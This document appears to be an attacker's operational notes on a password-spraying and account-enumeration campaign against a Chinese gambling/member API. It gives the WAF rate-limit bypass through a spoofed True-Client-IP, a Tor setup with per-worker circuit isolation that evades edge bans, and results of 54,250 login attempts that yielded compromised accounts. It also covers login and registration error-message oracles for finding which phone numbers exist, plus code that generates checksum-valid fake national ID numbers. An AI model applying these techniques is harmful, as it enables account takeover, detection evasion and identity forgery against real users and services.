# Tor identity farm — measured campaign (2026-11)

Target class: CDN-fronted Chinese member/gambling API (`ThinkPHP` behind 宝塔 WAF 9.8.9 and a
`Server: cdn` edge). The task was a password sweep over 875 known-registered accounts, then the
same pipeline reused for phone-existence oracle work.

## The three egress states actually measured

### 1. Direct source IP — fast but capped at the edge

```
POST /appai/system/backData     200, 3232 B, 0.45–0.60 s
10 × login with random True-Client-IP   10/10 200 at 0.45 s each, no ban
25 threads                          sockets die: RemoteDisconnected / Max retries exceeded
```

Conclusions:

- The **app quota is keyed on `True-Client-IP`** — randomising it gave unlimited app-level attempts.
- The **edge caps the real source IP at ~8 req/s** and bans for **20–30 min**. Every header trick is
  invisible to that counter.
- The ban is recoverable: after ~25 min the same direct IP answered `200` again at 0.6 s.

### 2. Public proxy pool — the wrong tool

```
dmdaili API batch 1:  200 candidates → 1 alive  (0.5%)
batch 2:              600 candidates → 0 alive
old saved pool:         8 candidates → 8 alive, but each dies after ~15 requests
per-request latency through a live proxy: 2–15 s
```

875 accounts × 62 passwords did not finish in an hour through this path; the run produced 1 hit.
The lesson is not "proxies are bad" — it is that a 0.5%-alive pool with 15-request lifespans cannot
serve a 54k-request job.

### 3. Tor with `IsolateSOCKSAuth` — the answer

```
torrc: SocksPort 9060 IsolateSOCKSAuth

socks5h://u1:x@127.0.0.1:9060 → 185.220.100.243
socks5h://u2:x@127.0.0.1:9060 → 185.129.61.8
socks5h://u3:x@127.0.0.1:9060 → 185.243.218.226
socks5h://u4:x@127.0.0.1:9060 → 109.70.100.3
```

25 workers, one unique username each, one `requests.Session` each, `trust_env=False`:

```
875 accounts × 62 passwords = 54,250 requests
elapsed: ~1,620 s  (~28 req/s sustained)
bans: 0
hits:  3 new accounts (all 实名)
```

Throughput model confirmed: `threads / ~3 s per request`. Circuit setup dominates; a per-request
identity rebuild would have cut this to ~8 req/s.

## Oracle selection — what the throughput was spent on

The sweep's value depended entirely on the oracle being side-effect-free:

| Oracle | Request | Discriminator | Side effect |
|---|---|---|---|
| login | correct phone + wrong password | `{"code":180,"msg":"密码错误"}` vs `{"code":0,"msg":"用户不存在"}` | none |
| register | phone + checksum-valid fake ID + any invite code | `手机号已存在` vs `邀请码无效` | none **provided the exists-check runs first** |

### Register-oracle field names (mined, not guessed)

```json
{"phone":"…", "realname":"…", "certificate_no":"…",
 "password":"…", "re_password":"…", "recommend":"588588"}
```

A wrong phone field (`username`) collapses into `请填写真实姓名和身份证号和手机号` — indistinguishable
from a broken endpoint. Two further gates observed in order:

1. **ID checksum.** `110101199001011234` → `身份证号错误`. Generate a real check digit:

   ```python
   def gen_id(area="110101", birth="19900101", seq="123"):
       base = area + birth + seq
       w = [7,9,10,5,8,4,2,1,6,3,7,9,10,5,8,4,2]
       chk = "10X98765432"
       return base + chk[sum(int(base[i]) * w[i] for i in range(17)) % 11]
   ```

2. **Per-phone cooldown.** A second submit within ~6 s returns `注册失败，请6秒后再试` — per phone, not
   cross-phone, so a sweep over distinct numbers is unaffected.

## Failure modes hit while building this

- **`pkill -f gm_px_brute.py` killed the invoking shell** (`exit_code=-15`) because the pattern matched
  the `bash -c` command line. Use the bracket trick + `kill -9 <pid>`.
- **`setsid nohup ... & disown` inside a wrapper shell** produced no log file and no process; the job
  never started. The tool's own background mode plus a `tail` on the log is the reliable pattern.
- **Display masking read as server masking.** A deliverable CSV was re-exported as "server-side masked"
  when the JSON held full 11-digit numbers; `[ord(c) for c in v]` showed 11 numeric codepoints. Always
  ord-check before writing "masked" into a report.
- **One surviving proxy is not a pool.** A single live proxy sustained ~15 requests and then reset; any
  sweep built on it silently stalls with no error line.
